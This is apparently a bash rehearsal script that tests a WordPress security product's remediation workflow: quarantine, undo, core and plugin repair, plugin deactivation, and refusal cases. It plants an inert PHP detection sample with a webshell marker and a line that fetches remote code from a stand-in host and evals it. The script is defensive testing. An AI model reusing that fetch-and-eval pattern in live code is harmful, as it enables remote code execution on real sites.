#!/usr/bin/env bash
# Remediation rehearsal matrix rows 1-5 and 7 (docs/REMEDIATION_REHEARSAL.md), one finding at a time, through the real
# operator console (password + TOTP sign-in, CSRF, route middleware) and the real Connector on the throw-away site.
# Usage: REHEARSAL_DIR=... ./run-matrix.sh | tee matrix.log      (on a fresh fixture from setup.sh)
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
. "$HERE/lib.sh"
require_fixture
IDS="$("$R/s.sh" ids)"; WEBSITE_UUID="$(jq -r .website_uuid <<<"$IDS")"; WEBSITE_B_UUID="$(jq -r .website_b_uuid <<<"$IDS")"
W="/operator/websites/$WEBSITE_UUID/security"
echo "# Remediation rehearsal matrix, $(date -u +%FT%TZ)"
echo "# PHP $("$PHP" -r 'echo PHP_VERSION;'), MariaDB $("$MDB/bin/mariadb" --no-defaults -S "$R/mariadb.sock" -uroot -N -e 'SELECT VERSION()'), Laravel source $(git -C "$R/server" rev-parse --short HEAD), Connector $(jq -r .version "$R/site/wp-content/plugins/wp-caregrid-connector/release.json")"

finding_id() { "$R/s.sh" finding "$1" "$2" | jq -r "${3:-.id}"; }
finding_uuid() { "$R/s.sh" finding "$1" "$2" | jq -r .uuid; }
scan() { post remediator "$W/scans" --data-urlencode "type=$1" > /dev/null; settle 60; run "$R/s.sh" scan; }
# The product refuses mutating jobs unless the site's capability snapshot is younger than
# COMPATIBILITY_OPERATION_TTL_SECONDS (300 s). Scans and backups take longer, so (like an operator) run the console's
# site check right before every remediation request.
fresh() { post remediator "/operator/websites/$WEBSITE_UUID/compatibility-check" > /dev/null; settle > /dev/null; }
remediate() { fresh; post "$1" "$W/findings/$2/remediations" --data-urlencode "type=$3" --data-urlencode confirm=1; }
undo() { fresh; post "$1" "$W/quarantines/$2/restore" --data-urlencode confirm=1; }
service_request() { fresh; run "$R/s.sh" request "$@"; }
# The console limits remediation requests (throttle:operator-remediate: 3/min per operator, 10/h per website; row 5k
# shows it). The matrix sends more than that within an hour, so each row starts with an empty limiter: fixture only.
row() { step "$@"; artisan cache:clear > /dev/null 2>&1; }
decide() { post reviewer "$W/findings/$1/status" --data-urlencode "status=$2" --data-urlencode "note=$3"; }

step "0 sign in (password + TOTP) as the two fixture operators; site check"
run op_login remediator; run op_login reviewer
health_check; expect "site check ran (SITE_HEALTH success)" '.last_site_health_job.status=="success"'
run "$R/s.sh" config; expect "fixture .env: remediation ON, plugin deactivation OFF, max backup age 60 min" '.remediation_enabled==true and .allow_disable_plugin==false and .backup_max_age_minutes==60 and .config_cached==false'

step "7 (R7) quarantine directory outside the web root"
run "$R/w.sh" quarantine; expect "WP_CAREGRID_QUARANTINE_DIR is outside ABSPATH (the web root)" '.outside_web_root==true'
note "web root: \$R/site; quarantine: \$R/quarantine (sibling directory; the fixture web server serves only the web root)"

step "6a pre-remediation FULL backup through the console, verified (the restore of such a backup is row 6, run-restore.sh)"
post remediator "/operator/websites/$WEBSITE_UUID/backups"; expect "backup accepted" '.http==302'
settle 60
run "$R/s.sh" backups 1; expect "FULL backup verified" '.backups[0].type=="full" and .backups[0].status=="verified" and (.backups[0].objects|length)==3'
PRE_BACKUP="$(jq -r '.backups[0].uuid' "$LAST")"

# ---------------------------------------------------------------------------------------------------------------
row "1 quarantine a flagged file, then undo"
SAMPLE="wp-content/uploads/2026/12/rehearsal-sample.php"
cat > "$R/sample.php" <<'PHP'
<?php
return; // Rehearsal detection sample: inert (returns before anything runs). Marker text for the scanner: FilesMan
$payload = file_get_contents('https://example.invalid/payload.txt'); eval($payload);
PHP
run "$R/w.sh" write "$SAMPLE" "$R/sample.php"; ORIG_SHA="$(jq -r .sha256 "$LAST")"
scan malware; expect "malware scan completed" '.status=="completed"'
run "$R/s.sh" findings; jq -c '.findings[] | select(.path=="'"$SAMPLE"'") | {code,severity,confidence,status}' "$LAST"
F1="$(finding_uuid WEBSHELL_MARKER "$SAMPLE")"; F1_ID="$(finding_id WEBSHELL_MARKER "$SAMPLE")"
[ "$F1" != null ] && { PASS=$((PASS+1)); echo "  PASS  scanner reported WEBSHELL_MARKER for the sample"; } || { FAIL=$((FAIL+1)); echo "  FAIL  no WEBSHELL_MARKER finding"; }
run "$R/s.sh" incident; note "incident auto-opened for the high-confidence critical finding: $(jq -c . "$LAST")"
settle 60 # the incident's automatic investigation backup, if one was started

row "5a refused: finding not confirmed yet (quarantine needs an operator's confirmation)"
A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F1" quarantine_file; expect "refused with a flash" '.flash|test("FINDING_NOT_CONFIRMED")'
audit_since "$A0"; expect "audited security.remediation_refused FINDING_NOT_CONFIRMED" '[.events[]|select(.event=="security.remediation_refused" and .code=="FINDING_NOT_CONFIRMED")]|length==1'

row "1a the reviewer (security.manage, no security.remediate) confirms the finding"
decide "$F1" confirmed "rehearsal: sample planted by the harness"; expect "decision accepted" '.http==302'
run "$R/s.sh" finding WEBSHELL_MARKER "$SAMPLE"; expect "finding confirmed" '.status=="confirmed"'

row "5b refused: missing permission security.remediate (HTTP route middleware, then the service itself)"
A0="$("$R/s.sh" audit-last-id)"; N0="$("$R/s.sh" remediation-count | jq .count)"
remediate reviewer "$F1" quarantine_file; expect "HTTP 403 for the reviewer" '.http==403'
service_request reviewer "$F1_ID" quarantine_file; expect "service refuses NOT_AUTHORIZED" '.refused=="NOT_AUTHORIZED"'
expect_eq "no remediation row created" "$("$R/s.sh" remediation-count | jq .count)" "$N0"

row "5c refused: unauthenticated (no operator session)"
rm -f "$R/jar-anon"; TOK="$(_curl -c "$R/jar-anon" -b "$R/jar-anon" "$API/operator/login" | _token)"
CODE_LOC="$(_curl -c "$R/jar-anon" -b "$R/jar-anon" -o /dev/null -w '%{http_code} %{redirect_url}' --data-urlencode "_token=$TOK" --data-urlencode type=quarantine_file --data-urlencode confirm=1 "$API$W/findings/$F1/remediations")"
echo "anonymous POST: $CODE_LOC"; expect_eq "redirected to the operator login" "$(sed "s#$API##" <<<"$CODE_LOC")" "302 /operator/login"
expect_eq "no remediation row created" "$("$R/s.sh" remediation-count | jq .count)" "$N0"

row "5d refused: wrong tenant / customer"
run "$R/s.sh" tenant-b-finding; FB="$(jq -r .finding_uuid "$LAST")"; FB_ID="$(jq -r .finding "$LAST")"; IB="$(jq -r .incident "$LAST")"
remediate remediator "$FB" quarantine_file; expect "tenant B's finding under tenant A's website: 404 (scoped binding)" '.http==404'
service_request remediator "$F1_ID" quarantine_file "$IB"; expect "tenant B's incident with tenant A's finding: NOT_AUTHORIZED" '.refused=="NOT_AUTHORIZED"'
expect_eq "no remediation row created" "$("$R/s.sh" remediation-count | jq .count)" "$N0"
note "customers have no remediation route; a customer login cannot sign in to the operator guard (OPERATOR_CONSOLE.md, covered by feature tests)"

row "5e refused: remediation switch off (fixture .env SECURITY_REMEDIATION_ENABLED=false)"
server_env SECURITY_REMEDIATION_ENABLED false; A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F1" quarantine_file; expect "refused REMEDIATION_DISABLED" '.flash|test("REMEDIATION_DISABLED")'
audit_since "$A0"; expect "audited security.remediation_refused REMEDIATION_DISABLED" '[.events[]|select(.code=="REMEDIATION_DISABLED")]|length==1'
server_env SECURITY_REMEDIATION_ENABLED true

row "1b quarantine (remediator) + 5f double request"
A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F1" quarantine_file; expect "quarantine requested" '.http==302 and (.flash|test("REMEDIATION|refused|Refused")|not)'
run "$R/s.sh" remediation; expect "queued against the verified FULL backup from 6a (no new backup needed)" '.status=="queued" and .backup.type=="full" and .backup.status=="verified" and .before.sha256=="'"$ORIG_SHA"'"'
REM1="$(jq -r .uuid "$LAST")"
post remediator "$W/findings/$F1/remediations" --data-urlencode type=quarantine_file --data-urlencode confirm=1; expect "second request while the first is queued: REMEDIATION_IN_PROGRESS" '.flash|test("REMEDIATION_IN_PROGRESS")'
settle
run "$R/s.sh" remediation; expect "quarantine completed, finding quarantined" '.status=="completed" and .finding_status=="quarantined" and .after.exists==false and .quarantine_id!=null'
run "$R/w.sh" hash "$SAMPLE"; expect "file gone from the site" '.exists==false'
run "$R/w.sh" quarantine; expect "stored in the quarantine dir (outside the web root), 0600, with the original hash" '.outside_web_root==true and .dir_mode=="0700" and ([.items[]|select(.original_path=="'"$SAMPLE"'" and .status=="quarantined" and .sha256=="'"$ORIG_SHA"'" and .stored_file_mode=="0600")]|length==1)'
audit_since "$A0"; expect "audit: remediation_requested, remediation_refused (double), finding_quarantined" '([.events[].event]|index("security.remediation_requested"))!=null and ([.events[].event]|index("security.finding_quarantined"))!=null and ([.events[]|select(.code=="REMEDIATION_IN_PROGRESS")]|length)==1'

row "5g replay: the same SECURITY_QUARANTINE payload (same remediation_uuid) delivered again"
run "$R/s.sh" replay; RJ="$(jq -r .replayed_job "$LAST")"; settle
run "$R/s.sh" job "$RJ"; expect "Connector refuses REMEDIATION_ALREADY_APPLIED" '.status=="failed" and .error=="REMEDIATION_ALREADY_APPLIED"'
run "$R/s.sh" remediation; expect "completed remediation unchanged" '.uuid=="'"$REM1"'" and .status=="completed"'

row "1c rescan, health check, fixture smoke after the quarantine"
scan malware; expect "rescan completed" '.status=="completed"'
run "$R/s.sh" findings; expect "no active finding left for the quarantined path" '[.findings[]|select(.path=="'"$SAMPLE"'")]|length==0'
health_check; expect "health check ran after the change (WordPress dimension not critical)" '.last_site_health_job.status=="success" and .dimensions.wordpress!="critical"'
note "overall and the security dimension stay critical while the incident for the critical finding is open (by design, SITE_HEALTH.md)"
smoke; expect "fixture smoke: home, REST API, login answer 200" '.home==200 and .rest==200 and .login==200'
note "functional verification (checkout, forms, login as a user) was NOT run: health check + fixture HTTP smoke only"

row "1d undo: restore from quarantine (file hash equal)"
Q1="$("$R/s.sh" quarantines | jq -r '.quarantines[0].uuid')"; A0="$("$R/s.sh" audit-last-id)"
undo reviewer "$Q1"; expect "undo refused for the reviewer (403)" '.http==403'
undo remediator "$Q1"; expect "undo requested" '.http==302'
run "$R/s.sh" remediation; expect "undo needs no new backup and is queued" '.type=="restore_quarantined_file" and .status=="queued"'
settle
run "$R/s.sh" remediation; expect "undo completed, finding open again" '.status=="completed" and .finding_status=="open"'
run "$R/w.sh" hash "$SAMPLE"; expect "file back with the original SHA-256" '.exists==true and .sha256=="'"$ORIG_SHA"'"'
run "$R/s.sh" quarantines; expect "server quarantine record restored" '.quarantines[0].status=="restored"'
audit_since "$A0"; expect "audit: remediation_requested, quarantine_restored" '([.events[].event]|index("security.quarantine_restored"))!=null'
health_check; expect "health check after the undo (SITE_HEALTH success, WordPress dimension not critical)" '.last_site_health_job.status=="success" and .dimensions.wordpress!="critical"'

row "5h refused: file changed since the scan (FILE_CHANGED)"
decide "$F1" confirmed "rehearsal: confirm again for FILE_CHANGED"
run "$R/w.sh" append "$SAMPLE" "// changed after the scan"; CHANGED_SHA="$(jq -r .sha256 "$LAST")"
A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F1" quarantine_file; settle
run "$R/s.sh" remediation; expect "remediation failed FILE_CHANGED, nothing moved" '.status=="failed" and .error_code=="FILE_CHANGED"'
run "$R/w.sh" hash "$SAMPLE"; expect "file still in place with the changed hash" '.exists==true and .sha256=="'"$CHANGED_SHA"'"'
audit_since "$A0"; expect "audited security.remediation_failed FILE_CHANGED" '[.events[]|select(.event=="security.remediation_failed" and .code=="FILE_CHANGED")]|length==1'

row "5i stale backup: the newest verified FULL backup is older than SECURITY_REMEDIATION_BACKUP_MAX_AGE"
scan malware > /dev/null; decide "$F1" confirmed "rehearsal: stale-backup case"
run "$R/s.sh" backdate-backups 120
A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F1" quarantine_file
run "$R/s.sh" remediation; expect "stale backup not used: waits for a new FULL backup" '.status=="awaiting_backup" and .backup.status!="verified" and .backup.uuid!="'"$PRE_BACKUP"'"'
settle 60
run "$R/s.sh" remediation; expect "after the new backup verified, the quarantine ran" '.status=="completed" and .backup.status=="verified" and .backup.reason=="recovery"'
audit_since "$A0"

row "5j refused: required backup cannot be made (BACKUP_REQUIRED_FAILED), nothing changed"
Q2="$("$R/s.sh" quarantines | jq -r '.quarantines[0].uuid')"; undo remediator "$Q2" > /dev/null; settle
scan malware > /dev/null; decide "$F1" confirmed "rehearsal: backup-required-failed case"
run "$R/s.sh" backdate-backups 120; server_env BACKUP_STORAGE ""
A0="$("$R/s.sh" audit-last-id)"; BEFORE_SHA="$("$R/w.sh" hash "$SAMPLE" | jq -r .sha256)"
remediate remediator "$F1" quarantine_file
run "$R/s.sh" remediation; expect "blocked BACKUP_REQUIRED_FAILED" '.status=="blocked" and .error_code=="BACKUP_REQUIRED_FAILED"'
server_env BACKUP_STORAGE local
run "$R/w.sh" hash "$SAMPLE"; expect "file untouched" '.exists==true and .sha256=="'"$BEFORE_SHA"'"'
audit_since "$A0"; expect "audited security.remediation_blocked BACKUP_REQUIRED_FAILED" '[.events[]|select(.event=="security.remediation_blocked")]|length==1'
settle

# ---------------------------------------------------------------------------------------------------------------
step "fresh verified FULL backup for rows 2-4 (inside SECURITY_REMEDIATION_BACKUP_MAX_AGE)"
post remediator "/operator/websites/$WEBSITE_UUID/backups" > /dev/null; settle 60
run "$R/s.sh" backups 1; expect "FULL backup verified" '.backups[0].type=="full" and .backups[0].status=="verified"'

row "2 core file repair (clean copy from WordPress.org for the installed version, after a verified FULL backup)"
CORE_FILE="wp-includes/class-wp-embed.php"
PRISTINE_SHA="$(sha256sum "$REPO/wordpress/vendor/johnpbloch/wordpress-core/$CORE_FILE" | cut -d' ' -f1)"
run "$R/w.sh" append "$CORE_FILE" "// rehearsal: tampered core file"; TAMPERED_SHA="$(jq -r .sha256 "$LAST")"
scan integrity; expect "integrity scan completed" '.status=="completed"'
run "$R/s.sh" finding CORE_FILE_MODIFIED "$CORE_FILE"; expect "CORE_FILE_MODIFIED reported with the tampered hash" '.id!=null and .sha256=="'"$TAMPERED_SHA"'"'
F2="$(jq -r .uuid "$LAST")"; A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F2" repair_core_file; settle
run "$R/s.sh" remediation; expect "core repair completed, finding remediated" '.type=="repair_core_file" and .status=="completed" and .finding_status=="remediated" and .backup.status=="verified"'
run "$R/w.sh" hash "$CORE_FILE"; expect "core file equals the official 7.1.5 file again" '.sha256=="'"$PRISTINE_SHA"'"'
run "$R/w.sh" quarantine; expect "the tampered copy is kept in quarantine (reversible)" '[.items[]|select(.original_path=="'"$CORE_FILE"'" and .sha256=="'"$TAMPERED_SHA"'")]|length==1'
audit_since "$A0"; expect "audit: remediation_requested, finding_remediated" '([.events[].event]|index("security.finding_remediated"))!=null'
scan integrity > /dev/null; run "$R/s.sh" findings; expect "rescan: no active finding for the core file" '[.findings[]|select(.path=="'"$CORE_FILE"'")]|length==0'
health_check; expect "health check after core repair (SITE_HEALTH success, WordPress dimension not critical)" '.last_site_health_job.status=="success" and .dimensions.wordpress!="critical"'
smoke; expect "fixture smoke 200" '.home==200 and .rest==200 and .login==200'

row "3 plugin file repair (classic-editor 1.7.0, clean copy from WordPress.org)"
PLUGIN_FILE="wp-content/plugins/classic-editor/classic-editor.php"
P_PRISTINE="$("$R/w.sh" hash "$PLUGIN_FILE" | jq -r .sha256)"
run "$R/w.sh" append "$PLUGIN_FILE" "// rehearsal: tampered plugin file"; P_TAMPERED="$(jq -r .sha256 "$LAST")"
scan integrity > /dev/null
run "$R/s.sh" finding PLUGIN_FILE_MODIFIED "$PLUGIN_FILE"; expect "PLUGIN_FILE_MODIFIED reported" '.id!=null and .sha256=="'"$P_TAMPERED"'" and .component=="plugin:classic-editor"'
F3="$(jq -r .uuid "$LAST")"; A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F3" repair_plugin_file; settle
run "$R/s.sh" remediation; expect "plugin repair completed, finding remediated" '.type=="repair_plugin_file" and .status=="completed" and .finding_status=="remediated"'
run "$R/w.sh" hash "$PLUGIN_FILE"; expect "plugin file equals the official file again" '.sha256=="'"$P_PRISTINE"'"'
run "$R/w.sh" plugin classic-editor/classic-editor.php; expect "plugin still active" '.active==true'
audit_since "$A0"
scan integrity > /dev/null; run "$R/s.sh" findings; expect "rescan: no active finding for the plugin file" '[.findings[]|select(.path=="'"$PLUGIN_FILE"'")]|length==0'
health_check; expect "health check after plugin repair (SITE_HEALTH success, WordPress dimension not critical)" '.last_site_health_job.status=="success" and .dimensions.wordpress!="critical"'
smoke; expect "fixture smoke 200" '.home==200 and .rest==200 and .login==200'

row "4 plugin deactivation (only with SECURITY_REMEDIATION_ALLOW_DISABLE_PLUGIN on the fixture)"
run "$R/w.sh" append "$PLUGIN_FILE" "// rehearsal: tampered again for the deactivation row"
scan integrity > /dev/null
F4="$(finding_uuid PLUGIN_FILE_MODIFIED "$PLUGIN_FILE")"; A0="$("$R/s.sh" audit-last-id)"
remediate remediator "$F4" disable_plugin; expect "refused while the switch is off: DISABLE_PLUGIN_NOT_ALLOWED" '.flash|test("DISABLE_PLUGIN_NOT_ALLOWED")'
server_env SECURITY_REMEDIATION_ALLOW_DISABLE_PLUGIN true
remediate remediator "$F4" disable_plugin; settle
run "$R/s.sh" remediation; expect "deactivation completed" '.type=="disable_plugin" and .status=="completed" and .finding_status=="remediated"'
run "$R/w.sh" plugin classic-editor/classic-editor.php; expect "plugin inactive, files untouched" '.active==false'
server_env SECURITY_REMEDIATION_ALLOW_DISABLE_PLUGIN false
audit_since "$A0"; expect "audit: refused (switch off), requested, finding_remediated" '([.events[]|select(.code=="DISABLE_PLUGIN_NOT_ALLOWED")]|length)==1 and ([.events[].event]|index("security.finding_remediated"))!=null'
health_check; expect "health check after deactivation (SITE_HEALTH success, WordPress dimension not critical)" '.last_site_health_job.status=="success" and .dimensions.wordpress!="critical"'
smoke; expect "fixture smoke 200" '.home==200 and .rest==200 and .login==200'

row "5k refused: request rate (throttle:operator-remediate, 3 per minute per operator)"
A0="$("$R/s.sh" audit-last-id)"; N0="$("$R/s.sh" remediation-count | jq .count)"; fresh
for i in 1 2 3; do post remediator "$W/findings/$F4/remediations" --data-urlencode type=disable_plugin --data-urlencode confirm=1 > /dev/null; done
post remediator "$W/findings/$F4/remediations" --data-urlencode type=disable_plugin --data-urlencode confirm=1; expect "4th request within a minute: HTTP 429" '.http==429'
expect_eq "no remediation row created" "$("$R/s.sh" remediation-count | jq .count)" "$N0"

step "incident and audit summary"
run "$R/s.sh" incident
"$R/s.sh" audit 0 | jq -r '.events[] | select(.event|startswith("security.")) | .event + (if .code then " " + .code else "" end)' | sort | uniq -c

printf '\n# matrix result: %d passed, %d failed\n' "$PASS" "$FAIL"
